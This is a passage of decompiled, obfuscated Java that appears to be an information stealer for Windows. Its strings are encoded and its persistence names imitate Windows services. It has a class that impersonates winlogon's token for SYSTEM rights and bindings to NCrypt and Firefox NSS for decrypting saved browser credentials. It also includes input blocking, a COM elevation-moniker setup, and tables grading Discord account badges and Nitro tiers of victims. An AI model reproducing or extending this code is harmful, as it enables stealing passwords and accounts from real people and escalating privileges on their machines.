        for (String string : new String[]{ipXbvnlzAGCN.f("MBhQFXEuSxw="), ipXbvnlzAGCN.f("MAJGAzA5HRwnVw=="), ipXbvnlzAGCN.f("PRhAFS8qV1J0HFVKUw=="), ipXbvnlzAGCN.f("IAJWHDYmViYrV0hGGDogCg=="), ipXbvnlzAGCN.f("OhNREWl/HRwnVw=="), ipXbvnlzAGCN.f("Iw5XGD45Xk9rHFVKUw=="), ipXbvnlzAGCN.f("JBJWAyskQRRpBh5XTjo="), ipXbvnlzAGCN.f("Ix9bBDA4WxYvHFVKUw=="), ipXbvnlzAGCN.f("OhtYBSw/QRgrXUIcUyc9"), ipXbvnlzAGCN.f("IwVRHTYuQRwvQF8cUyc9"), ipXbvnlzAGCN.f("MhFAFS0tS1c6SlU="), ipXbvnlzAGCN.f("MRtRHjsuQVc6SlU="), ipXbvnlzAGCN.f("PRhAGTAlHRwnVw=="), ipXbvnlzAGCN.f("PBVHGTsiUhdxV0hX"), ipXbvnlzAGCN.f("PAJAHDAkWFc6SlU="), ipXbvnlzAGCN.f("Jx9BHjsuQRs2QFQcUyc9"), ipXbvnlzAGCN.f("JBhGFHEuSxw="), ipXbvnlzAGCN.f("Ng9XFTNlVgE6"), ipXbvnlzAGCN.f("IxhDFS07XQ1xV0hX")}) {
            hashMap.put(string, "\ud83d\udcdd Productivity");
        }
        for (String string : new String[]{ipXbvnlzAGCN.f("PRhQFXEuSxw="), ipXbvnlzAGCN.f("Iw5AGDAlHRwnVw=="), ipXbvnlzAGCN.f("Iw5AGDAlRFc6SlU="), ipXbvnlzAGCN.f("ORZCEShlVgE6"), ipXbvnlzAGCN.f("ORZCEXEuSxw=")}) {
            hashMap.put(string, "\u2699\ufe0f Developer");
        }
        d = Collections.unmodifiableMap(hashMap);
        a = null;
        v = 8888;
        a = null;
        e = Map.ofEntries((Map.Entry[])new Map.Entry[]{Map.entry((Object)ipXbvnlzAGCN.f("PRxWGTctURwwVVFXVzA9Bz5ENRlfHzspVh84QldZWDE="), (Object)ipXbvnlzAGCN.f("HhJAETIqQBI=")), Map.entry((Object)ipXbvnlzAGCN.f("MhFWEz0hQxsvVFFWWjQ1Bz9CPx9fFTokVxQ+X1NUWjw="), (Object)ipXbvnlzAGCN.f("HhZAGA==")), Map.entry((Object)ipXbvnlzAGCN.f("OBtTGDclWBw6U1xRWTcyBTNPOR1QETouVB4yVF1eRjM="), (Object)ipXbvnlzAGCN.f("CRJGGTAl")), Map.entry((Object)ipXbvnlzAGCN.f("MRFaETonXhYyV1lfXjMoAjVLPR1bADcjQxI0XVxYRj4="), (Object)ipXbvnlzAGCN.f("Ax9VHiskXg==")), Map.entry((Object)ipXbvnlzAGCN.f("OxlSETEgXRY8VFVdUD08CzVCOh1aHTclVRc0Vl5TVzs="), (Object)ipXbvnlzAGCN.f("EBhdHj0qQBw=")), Map.entry((Object)ipXbvnlzAGCN.f("MhRZETwkVxI1UFRVWzA0CjdDPBtZFDUkXRAzWVRQVTc="), (Object)ipXbvnlzAGCN.f("ARZWEiY=")), Map.entry((Object)ipXbvnlzAGCN.f("NxpfETIoWBcwVVtVVTs+BzpDNxNXFzcqUBE0V1pXVy8="), (Object)ipXbvnlzAGCN.f("GBJEHC0=")), Map.entry((Object)ipXbvnlzAGCN.f("PhxEFTghWBszWVtXUD47CTxMOBZeEzUmUhs2WFhRWjg="), (Object)ipXbvnlzAGCN.f("HhZTGTwUdh06XA==")), Map.entry((Object)ipXbvnlzAGCN.f("NRleGDIgWxEyWVJYXTQ5DTxFMBlaHzgqVBY4UF5XUzw="), (Object)ipXbvnlzAGCN.f("ARhaGTE=")), Map.entry((Object)ipXbvnlzAGCN.f("NhBeGTshUQk4XllRXjs7ADxFMRRWFDEpVhwvQldWRjc="), (Object)ipXbvnlzAGCN.f("BwVBAys="))});
        n = false;
        o = false;
        p = false;
        q = false;
        A = null;
        c = new String[]{"MicrosoftWindowsPerformanceRecorder", "MicrosoftWindowsTelemetryService", "WindowsDefenderHealthCheck"};
        r = false;
        d = Set.of((Object)ipXbvnlzAGCN.f("Nx5HEzA5Vw=="), (Object)ipXbvnlzAGCN.f("IANRETI="), (Object)ipXbvnlzAGCN.f("JxJYFTg5UhQ="), (Object)ipXbvnlzAGCN.f("IAdbBDYtSg=="), (Object)ipXbvnlzAGCN.f("JxZGESYiUBA="));
        B = ipXbvnlzAGCN.f("cFcKTmF1DUd/dnlhdRAKKw1wASh2PBAIeCYMZnFgYn8YBCdTNx5HGDIyRxE=");
        C = ipXbvnlzAGCN.f("cFcITGN3D0V/dnlhdRAKKw1wASh2PBAIeCYafHQSdjQtHTZIIB9ZCSsj");
        f = List.of((Object)ipXbvnlzAGCN.f("IRJZHysuHhgqRlgfUT4sCiVAKllQGSwoXAs7HFdV"), (Object)ipXbvnlzAGCN.f("IRJZHysuHhgqRlgfUT4sCiVAKllXETEqQQBxVllBVTAqC3xGNA=="), (Object)ipXbvnlzAGCN.f("IRJZHysuHhgqRlgfUT4sCiVAKllEBD1lVxAsUV9AUnE/CA=="), (Object)ipXbvnlzAGCN.f("IRJZHysuHhgqRlgfUT4sCiVAKllQGSwoXAs7HFNdWw=="));
        g = (int)List.of((Object)ipXbvnlzAGCN.f("IA5HBDomQRwsV0QcUyc9"), (Object)ipXbvnlzAGCN.f("AA5HBDomYwswQlVAQjY9HAJTPANREysiXBdxV0hX"), (Object)ipXbvnlzAGCN.f("IQRAAioiHRwnVw=="), (Object)ipXbvnlzAGCN.f("IRJVFzolRxpxV0hX"), (Object)ipXbvnlzAGCN.f("MRRQFTsiR1c6SlU="), (Object)ipXbvnlzAGCN.f("ARJXHykuQQAbQFlEU3E9Fzc="));
        w = 0;
        f = new HashMap();
        g = (int)new HashMap();
        e = Set.of((Object)"nitro", (Object)"nitro_bronze", (Object)"nitro_silver", (Object)"nitro_gold", (Object)"nitro_platinum", (Object)"nitro_diamond", (Object)"nitro_emerald", (Object)"nitro_ruby", (Object)"nitro_opal");
        ipXbvnlzAGCN.a("staff", "<:staff:1362105228719034679>", 1, true);
        ipXbvnlzAGCN.a("active_developer", "<:activedev:1362104965065212074>", 0x400000, false);
        ipXbvnlzAGCN.a("early_supporter", "<:pig:1362105166811103515>", 512, true);
        ipXbvnlzAGCN.a("verified_developer", "<:dev:1362105068060676329>", 131072, true);
        ipXbvnlzAGCN.a("certified_moderator", "<:mod:1362105108170539229>", 262144, true);
        ipXbvnlzAGCN.a("bug_hunter_level_1", "<:bughunter1:1362105034157981758>", 8, true);
        ipXbvnlzAGCN.a("bug_hunter_level_2", "<:bughunter2:1362105047462314293>", 16384, true);
        ipXbvnlzAGCN.a("partner", ipXbvnlzAGCN.f("b00HRWl7BxYzVlRbRTw3HTZRMgVAHjo5CUhrCgMCBmhsX2IVakMDRmt5A0xh"), 2, true);
        ipXbvnlzAGCN.a("hypesquad_house_1", "<:bravery:1362105004089147784>", 64, false);
        ipXbvnlzAGCN.a("hypesquad_house_2", "<:brilliance:1362105019066748968>", 128, false);
        ipXbvnlzAGCN.a("hypesquad_house_3", "<:balance:1362104986330202172>", 256, false);
        ipXbvnlzAGCN.a("hypesquad", "<:events:1362105087006212456>", 4, true);
        ipXbvnlzAGCN.k("nitro", "<a:nitro:1362115714185691186>");
        ipXbvnlzAGCN.k("nitro_bronze", "<:bronze:1365454925357645994>");
        ipXbvnlzAGCN.k("nitro_silver", "<:silver:1365454972962996254>");
        ipXbvnlzAGCN.k("nitro_gold", "<:gold:1365454994337435739>");
        ipXbvnlzAGCN.k("nitro_platinum", "<:platinum:1365455020690243737>");
        ipXbvnlzAGCN.k("nitro_diamond", "<:diamond:1365455075937488967>");
        ipXbvnlzAGCN.k("nitro_emerald", "<:emerald:1365455096296509524>");
        ipXbvnlzAGCN.k("nitro_ruby", "<:ruby:1365455125187137536>");
        ipXbvnlzAGCN.k("nitro_opal", "<:opal:1365455150260551740>");
        ipXbvnlzAGCN.k("guild_booster_lvl1", "<:boost1:1362104840250986667>");
        ipXbvnlzAGCN.k("guild_booster_lvl2", "<:boost2:1362104851575607636>");
        ipXbvnlzAGCN.k("guild_booster_lvl3", "<:boost3:1362104863084904830>");
        ipXbvnlzAGCN.k("guild_booster_lvl4", "<:boost4:1362104873600024857>");
        ipXbvnlzAGCN.k("guild_booster_lvl5", "<:boost5:1362104892226928812>");
        ipXbvnlzAGCN.k("guild_booster_lvl6", "<:boost6:1362104904348467431>");
        ipXbvnlzAGCN.k("guild_booster_lvl7", "<:boost7:1362104916247707658>");
        ipXbvnlzAGCN.k("guild_booster_lvl8", "<:boost8:1362104931745530197>");
        ipXbvnlzAGCN.k("guild_booster_lvl9", "<:boost9:1362104950938796164>");
        ipXbvnlzAGCN.k("quest_completed", "<:quest:1362105209496801290>");
        ipXbvnlzAGCN.k("orb_profile_badge", "<:orbs:1479295193554616432>");
        ipXbvnlzAGCN.k("legacy_username", "<:4583legacyusernamebadge:1477330389520351232>");
        a = new Guid.CLSID("{3E5FC7F9-9A51-4367-9063-A120244FBEC7}");
        a = new Guid.IID("{6EDD6D74-C007-4E75-B76A-E5740995E24C}");
    }

    static interface User32Lib
    extends Library {
        public Pointer WindowFromPoint(WinPoint var1);

        public boolean GetWindowRect(Pointer var1, int[] var2);

        public boolean PostMessage(Pointer var1, int var2, long var3, long var5);

        public long SendMessageW(Pointer var1, int var2, long var3, long var5);

        public boolean ScreenToClient(Pointer var1, WinPoint var2);

        public Pointer ChildWindowFromPoint(Pointer var1, WinPoint var2);

        public boolean BringWindowToTop(Pointer var1);

        public boolean SetForegroundWindow(Pointer var1);

        public boolean ShowWindow(Pointer var1, int var2);

        public Pointer GetForegroundWindow();
    }

    public static class WinPoint
    extends Structure {
        public int x;
        public int y;

        public WinPoint() {
        }

        public WinPoint(int n, int n2) {
            this.x = n;
            this.y = n2;
        }

        protected List<String> getFieldOrder() {
            return List.of((Object)"x", (Object)"y");
        }
    }

    public static final class m
    implements AutoCloseable {
        private WinNT.HANDLE a;
        private WinNT.HANDLE b;
        private WinNT.HANDLE c;

        m() throws IOException {
            ipXbvnlzAGCN.b();
            int n = ipXbvnlzAGCN.a(ipXbvnlzAGCN.f("JB5aHDAsXBdxV0hX"));
            if (n == 0) {
                throw new IOException(ipXbvnlzAGCN.f("JB5aHDAsXBdxV0hXFjE3G3JHPAJaFA=="));
            }
            this.a = Kernel32.INSTANCE.OpenProcess(0x1F0FFF, false, n);
            if (this.a == null || WinBase.INVALID_HANDLE_VALUE.equals((Object)this.a)) {
                throw new IOException("OpenProcess(winlogon) failed, error=" + Kernel32.INSTANCE.GetLastError());
            }
            WinNT.HANDLEByReference hANDLEByReference = new WinNT.HANDLEByReference();
            if (!Advapi32.INSTANCE.OpenProcessToken(this.a, 10, hANDLEByReference)) {
                throw new IOException(ipXbvnlzAGCN.f("HAdRHg85XBo6QUNmWTQ9AXpWOhlYHzgkXVB/VFFbWjo8Q3JEIQVbAmI=") + Kernel32.INSTANCE.GetLastError());
            }
            this.b = hANDLEByReference.getValue();
            WinNT.HANDLEByReference hANDLEByReference2 = new WinNT.HANDLEByReference();
            if (!Advapi32.INSTANCE.DuplicateToken(this.b, 2, hANDLEByReference2)) {
                throw new IOException(ipXbvnlzAGCN.f("FwJEHDYoUg06Zl9ZUzFwGDtPPxhTHzFiEx8+W1xXUnN4CiBTPAUJ") + Kernel32.INSTANCE.GetLastError());
            }
            this.c = hANDLEByReference2.getValue();
            if (!Advapi32.INSTANCE.ImpersonateLoggedOnUser(this.c)) {
                throw new IOException("ImpersonateLoggedOnUser(winlogon) failed, error=" + Kernel32.INSTANCE.GetLastError());
            }
        }

        @Override
        public void close() {
            Advapi32.INSTANCE.RevertToSelf();
            ipXbvnlzAGCN.a(this.c);
            ipXbvnlzAGCN.a(this.b);
            ipXbvnlzAGCN.a(this.a);
            this.c = null;
            this.b = null;
            this.a = null;
        }
    }

    public static class i {
        public byte[] e;
        public int D;
        public byte[] f;
        public byte[] g;
        public byte[] h;
        public byte[] i;
    }

    static interface NCryptLib
    extends StdCallLibrary {
        public static final NCryptLib INSTANCE = (NCryptLib)Native.load((String)"ncrypt", NCryptLib.class, (Map)W32APIOptions.UNICODE_OPTIONS);

        public int NCryptOpenStorageProvider(PointerByReference var1, WString var2, int var3);

        public int NCryptOpenKey(Pointer var1, PointerByReference var2, WString var3, int var4, int var5);

        public int NCryptDecrypt(Pointer var1, byte[] var2, int var3, Pointer var4, byte[] var5, int var6, IntByReference var7, int var8);

        public int NCryptFreeObject(Pointer var1);
    }

    public static final class d {
        public final String O;
        public final String P;
        public final Path d;
        public final boolean t;
        public final boolean u;
        public final String Q;

        public d(String string, String string2, Path path, boolean bl, String string3, boolean bl2) {
            this.O = string;
            this.P = string2;
            this.d = path;
            this.t = bl;
            this.u = bl2;
            this.Q = string3;
        }

        public Path w() {
            if (this.u || this.t) {
                return this.d;
            }
            return this.d.resolve(ipXbvnlzAGCN.f("BgRRAn8PUg0+"));
        }

        public Path x() {
            if (this.u) {
                return this.w().resolve(ipXbvnlzAGCN.f("HxhXETNrYA0+RlU="));
            }
            if (this.t) {
                return this.w().resolve(ipXbvnlzAGCN.f("HxhXETNrYA0+RlU="));
            }
            return ipXbvnlzAGCN.a(this.d);
        }

        public Path a(String string) {
            return ipXbvnlzAGCN.b(this.w().resolve(string));
        }

        public Path b(String string) {
            return this.w().resolve(string).resolve(ipXbvnlzAGCN.f("HxhTGTFrdxgrUw=="));
        }

        public Path c(String string) {
            return c.resolve(ipXbvnlzAGCN.b(this.O, string));
        }

        public Path d(String string) {
            return this.c(string).resolve(ipXbvnlzAGCN.f("MBhbGzYuQFcrSkQ="));
        }

        public Path e(String string) {
            return this.c(string).resolve(ipXbvnlzAGCN.f("IxZHAygkQR1xRkhG"));
        }

        public Path f(String string) {
            return this.w().resolve(string).resolve(ipXbvnlzAGCN.f("BBJWUBsqRxg="));
        }

        public Path g(String string) {
            return this.c(string).resolve(ipXbvnlzAGCN.f("MgJAHzkiXxVxRkhG"));
        }
    }

    static final class h {
        final int C;
        final JsonNode a;
        final String V;
        final Map<String, String> h;

        h(int n, JsonNode jsonNode, String string, Map<String, String> map) {
            this.C = n;
            this.a = jsonNode;
            this.V = string;
            this.h = map;
        }
    }

    static final class k {
        final int E;
        final String Y;

        k(int n, String string) {
            this.E = n;
            this.Y = string;
        }
    }

    static interface User32Extra
    extends StdCallLibrary {
        public static final User32Extra INSTANCE = (User32Extra)Native.load((String)"user32", User32Extra.class, (Map)W32APIOptions.DEFAULT_OPTIONS);

        public boolean BlockInput(boolean var1);

        public int MessageBoxW(WinDef.HWND var1, WString var2, WString var3, int var4);
    }

    public static final class l {
        public final String Z;
        public final byte[] k;

        public l(String string, byte[] byArray) {
            this.Z = string;
            this.k = byArray;
        }
    }

    static class c {
        final String N;
        final int A;
        final boolean s;

        c(String string, int n, boolean bl) {
            this.N = string;
            this.A = n;
            this.s = bl;
        }
    }

    static class g {
        final int B;
        final String U;

        g(int n, String string) {
            this.B = n;
            this.U = string;
        }
    }

    static interface NssLib
    extends Library {
        public int NSS_Init(String var1);

        public int NSS_InitReadWrite(String var1);

        public int NSS_Shutdown();

        public int PK11SDR_Decrypt(SECItem.ByReference var1, SECItem.ByReference var2, Pointer var3);
    }

    public static class SECItem
    extends Structure {
        public int type;
        public Pointer data;
        public int len;

        protected List<String> getFieldOrder() {
            return List.of((Object)"type", (Object)"data", (Object)"len");
        }

        public static class ByReference
        extends SECItem
        implements Structure.ByReference {
        }
    }

    public static final class f {
        public final byte[] c;
        public final byte[] d;

        public f(byte[] byArray, byte[] byArray2) {
            this.c = byArray != null ? byArray : new byte[]{};
            this.d = byArray2 != null ? byArray2 : new byte[]{};
        }

        public boolean n() {
            return this.c.length == 32;
        }

        public boolean o() {
            return this.d.length == 32;
        }
    }

    public static class e {
        public final String R;
        public final String S;
        public final String T;
        public final boolean v;
        public final long i;
        public final byte[] b;

        public e(String string, String string2, String string3, boolean bl, long l2, byte[] byArray) {
            this.R = string;
            this.S = string2;
            this.T = string3;
            this.v = bl;
            this.i = l2;
            this.b = byArray;
        }
    }

    public static class j {
        public final String W;
        public final String X;
        public final byte[] j;

        public j(String string, String string2, byte[] byArray) {
            this.W = string;
            this.X = string2;
            this.j = byArray;
        }
    }

    public static class b {
        public final String I;
        public final String J;
        public final String K;
        public final byte[] a;
        public final String L;
        public final String M;

        public b(String string, String string2, String string3, byte[] byArray, String string4, String string5) {
            this.I = string;
            this.J = string2;
            this.K = string3;
            this.a = byArray;
            this.L = string4;
            this.M = string5;
        }
    }

    public static class NtProcessInfo
    extends Structure {
        public Pointer Reserved1;
        public Pointer PebBaseAddress;
        public Pointer Reserved2_0;
        public Pointer Reserved2_1;
        public Pointer UniqueProcessId;
        public Pointer Reserved3;

        protected List<String> getFieldOrder() {
            return Arrays.asList("Reserved1", "PebBaseAddress", "Reserved2_0", "Reserved2_1", "UniqueProcessId", "Reserved3");
        }
    }

    public static interface NtdllExt
    extends Library {
        public static final NtdllExt INSTANCE = (NtdllExt)Native.load((String)"ntdll", NtdllExt.class, (Map)W32APIOptions.DEFAULT_OPTIONS);

        public int NtQueryInformationProcess(WinNT.HANDLE var1, int var2, Structure var3, int var4, IntByReference var5);
    }

    public static interface Ole32Ext
    extends Library {
        public static final Ole32Ext INSTANCE = (Ole32Ext)Native.load((String)"ole32", Ole32Ext.class, (Map)W32APIOptions.DEFAULT_OPTIONS);

        public int CoInitializeEx(Pointer var1, int var2);

        public int CoGetObject(WString var1, Structure var2, Guid.IID var3, PointerByReference var4);

        public void CoUninitialize();
    }

    public static class BIND_OPTS3
    extends Structure {
        public int cbStruct;
        public int grfFlags;
        public int grfMode;
        public int dwTickCountDeadline;
        public int dwTrackFlags;
        public int dwClassContext;
        public int locale;
        public Pointer pServerInfo;
        public WinDef.HWND hwnd;

        protected List<String> getFieldOrder() {
            return Arrays.asList("cbStruct", "grfFlags", "grfMode", "dwTickCountDeadline", "dwTrackFlags", "dwClassContext", "locale", "pServerInfo", "hwnd");
        }
    }
}
